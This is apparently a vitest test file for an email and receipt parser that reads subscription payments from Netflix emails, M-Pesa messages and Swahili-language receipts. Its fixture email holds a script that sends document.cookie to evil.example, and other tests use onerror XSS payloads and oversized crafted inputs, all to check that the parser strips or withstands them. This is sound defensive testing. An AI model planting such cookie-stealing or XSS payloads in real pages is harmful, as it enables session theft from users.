import { describe, expect, it, vi, afterEach, beforeEach } from 'vitest';
import { htmlToText, decodeEntities } from './html';
import { looksLikeEml, parseEml, textToBinary } from './mime';
import { amountsIn, datesIn, parseReceipt } from './receipt';

beforeEach(() => { vi.useFakeTimers(); vi.setSystemTime(new Date(2026, 11, 15)); });
afterEach(() => vi.useRealTimers());

const NETFLIX_EML = [
  'Return-Path: <info@account.netflix.com>',
  'From: Netflix <info@account.netflix.com>',
  'To: someone@example.com',
  'Subject: =?UTF-8?Q?Your_Netflix_membership_=E2=80=93_payment_received?=',
  'Date: Mon, 1 Dec 2026 09:14:02 +0000',
  'MIME-Version: 1.0',
  'Content-Type: multipart/alternative; boundary="b1"',
  '',
  '--b1',
  'Content-Type: text/plain; charset=utf-8',
  '',
  'Thanks for your payment.',
  '--b1',
  'Content-Type: text/html; charset=utf-8',
  'Content-Transfer-Encoding: quoted-printable',
  '',
  '<html><head><style>.x{color:red}</style><title>Receipt</title></head><body>',
  '<script>fetch("https://evil.example/steal?"+document.cookie)</script>',
  '<img src=3D"https://tracker.example/p.gif" onerror=3D"alert(1)">',
  '<table><tr><td>Plan</td><td>Standard, billed monthly</td></tr>',
  '<tr><td>Subtotal</td><td>US$13.00</td></tr>',
  '<tr><td>VAT</td><td>US$2.49</td></tr>',
  '<tr><td><b>Total</b></td><td><b>US$15.49</b></td></tr></table>',
  '<p>Your next billing date is 1 January 2027.</p>',
  '<p>Questions? Visit help.netflix.com &amp; more =E2=80=94 thanks</p>',
  '</body></html>',
  '--b1--',
  '',
].join('\r\n');

describe('html to text', () => {
  it('keeps text, drops scripts, styles, tags and decodes entities', () => {
    const t = htmlToText('<style>p{}</style><p>Hi &amp; bye</p><script>alert(1)</script><div>Total&nbsp;TZS&#160;5,000</div><!-- hidden -->');
    expect(t).toBe('Hi & bye\nTotal TZS 5,000');
    expect(t).not.toMatch(/alert|style/);
  });
  it('drops the rest after an unclosed tag or script instead of showing markup', () => {
    expect(htmlToText('ok<script>evil(')).toBe('ok');
    expect(htmlToText('ok<a href="x')).toBe('ok');
  });
  it('rejects bad numeric entities', () => {
    expect(decodeEntities('&#xD800;&#9999999;&#65;')).toBe('��A');
  });
  it('stays fast on crafted markup', () => {
    const evil = '<b>x</b><td>'.repeat(100_000) + '<style></style><script>'.repeat(30_000) + '<!--'.repeat(30_000) + '&#'.repeat(30_000);
    const t0 = performance.now();
    htmlToText(evil);
    expect(performance.now() - t0).toBeLessThan(1000);
  });
});

describe('mime', () => {
  it('reads headers, encoded words and the richer HTML part', () => {
    const raw = textToBinary(NETFLIX_EML);
    expect(looksLikeEml(raw)).toBe(true);
    const e = parseEml(raw);
    expect(e.subject).toBe('Your Netflix membership – payment received');
    expect(e.fromName).toBe('Netflix');
    expect(e.fromAddress).toBe('info@account.netflix.com');
    expect(e.text).toContain('Total');
    expect(e.text).toContain('& more — thanks');
    expect(e.text).not.toMatch(/fetch|evil|tracker|onerror|<img/);
  });
  it('decodes base64 parts in other charsets and skips attachments', () => {
    const latin = btoa(String.fromCharCode(...[...'Café total EUR 9.99'].map((c) => c.charCodeAt(0))));
    const raw = [
      'From: "Shop" <billing@shop.example>', 'Subject: Receipt', 'Content-Type: multipart/mixed; boundary=zz', '',
      '--zz', 'Content-Type: text/plain; charset=iso-8859-1', 'Content-Transfer-Encoding: base64', '', latin,
      '--zz', 'Content-Type: text/plain', 'Content-Disposition: attachment; filename=x.txt', '', 'Total USD 999999',
      '--zz--', '',
    ].join('\n');
    const e = parseEml(textToBinary(raw));
    expect(e.text).toBe('Café total EUR 9.99');
  });
  it('does not treat ordinary pasted text as a raw email', () => {
    expect(looksLikeEml(textToBinary('Hello\nTotal: TZS 5,000\n'))).toBe(false);
  });
  it('stops at the depth and part limits', () => {
    let raw = 'Content-Type: text/plain\n\nTotal TZS 1,000';
    for (let i = 0; i < 50; i++) raw = `Content-Type: multipart/mixed; boundary=b${i}\n\n--b${i}\n${raw}\n--b${i}--\n`;
    raw = 'From: a@b.c\nSubject: s\n' + raw;
    expect(parseEml(textToBinary(raw)).text).toBe('');
  });
});

describe('receipt reader', () => {
  it('reads a Netflix email: preset, total not subtotal, cycle and next date', () => {
    const r = parseReceipt(parseEml(textToBinary(NETFLIX_EML)))!;
    expect(r).toMatchObject({ name: 'Netflix', presetId: 'netflix', amount: 15.49, currency: 'USD', cycle: 'monthly', cycleGuessed: false, date: '2026-12-01', nextRenewal: '2027-01-01' });
    expect(r.evidence).toContain('Total');
  });
  it('reads a pasted M-Pesa payment message', () => {
    const r = parseReceipt({ text: 'QLC2XYZ12A Confirmed. Tsh51,000.00 paid to DSTV TANZANIA on 1/12/26 at 9:15 AM. New M-Pesa balance is Tsh120,500.00. Transaction cost, Tsh0.00.' })!;
    expect(r).toMatchObject({ name: 'DStv', presetId: 'dstv', amount: 51000, currency: 'TZS', date: '2026-12-01' });
  });
  it('reads shilling amounts written with /= and Swahili billing words', () => {
    const r = parseReceipt({ text: 'Risiti ya malipo\nHuduma: Fiber Home 20Mbps\nJumla: 95,000/=\nTarehe: 05/12/2026\nKifurushi kinaisha: 04/01/2027' })!;
    expect(r).toMatchObject({ name: 'Fiber Home 20Mbps', amount: 95000, currency: 'TZS', date: '2026-12-05', nextRenewal: '2027-01-04', cycle: 'monthly', cycleGuessed: false });
  });
  it('uses the sender when no preset matches and guesses monthly when no cycle is stated', () => {
    const r = parseReceipt({ fromName: 'Acme Hosting Billing', fromAddress: 'billing@acmehost.example', subject: 'Invoice paid', text: 'Amount paid: KES 1,200' })!;
    expect(r).toMatchObject({ name: 'Acme Hosting', amount: 1200, currency: 'KES', cycleGuessed: true });
  });
  it('picks up yearly plans from the dates or the words', () => {
    const r = parseReceipt({ subject: 'Your annual plan', text: 'Dropbox Plus\nTotal charged $119.88\nRenews on Dec 3, 2027', date: 'Wed, 3 Dec 2026 10:00:00 +0000' })!;
    expect(r).toMatchObject({ name: 'Dropbox', cycle: 'yearly', nextRenewal: '2027-12-03' });
  });
  it('returns nothing when there is no amount with a currency', () => {
    expect(parseReceipt({ text: 'Hi, see you on Friday at 10. Room 12.' })).toBeUndefined();
    expect(parseReceipt({ text: 'Thanks!' })).toBeUndefined();
  });
  it('keeps hostile sender names plain and short', () => {
    const r = parseReceipt({ fromName: '<img src=x onerror=alert(1)>\u0007' + 'A'.repeat(500), text: 'Total TZS 1,000' })!;
    expect(r.name).not.toMatch(/[<>\u0007]/); // oxlint-disable-line no-control-regex
    expect(r.name.length).toBeLessThanOrEqual(60);
  });
  it('rejects absurd amounts', () => {
    expect(amountsIn('Total USD 99999999999999')).toEqual([]);
  });
  it('reads common date forms, day first', () => {
    expect(datesIn('on 03/04/2026, 2026-12-01, 1st Dec 2026, Dec 2, 2026 and 31/02/2026')).toEqual(['2026-04-03', '2026-12-01', '2026-12-01', '2026-12-02']);
  });
});

describe('hostile input stays bounded', () => {
  const fast = (fn: () => void) => { const t0 = performance.now(); fn(); return performance.now() - t0; };
  it('long lines of digits, currency signs and dates', () => {
    const line = ('$1,' .repeat(20_000)) + '\n' + ('TZS 1/1/1 '.repeat(15_000)) + '\n' + ('paid to ' + 'a'.repeat(50) + ' ').repeat(3000);
    expect(fast(() => parseReceipt({ text: line }))).toBeLessThan(1500);
  });
  it('a 5 MB email with thousands of boundaries and parts', () => {
    const parts = Array.from({ length: 5000 }, () => '--x\nContent-Type: text/plain\n\nTotal TZS 1,000').join('\n');
    const raw = 'From: a@b.c\nSubject: s\nContent-Type: multipart/mixed; boundary=x\n\n' + parts + '\n' + 'A'.repeat(4_000_000);
    expect(fast(() => parseEml(textToBinary(raw)))).toBeLessThan(2000);
  });
  it('base64 and quoted-printable garbage', () => {
    const raw = 'From: a@b.c\nSubject: =?x?B?' + '!'.repeat(1500) + '?=\nContent-Transfer-Encoding: quoted-printable\n\n' + '=ZZ='.repeat(500_000);
    expect(fast(() => parseEml(textToBinary(raw)))).toBeLessThan(2000);
  });
});
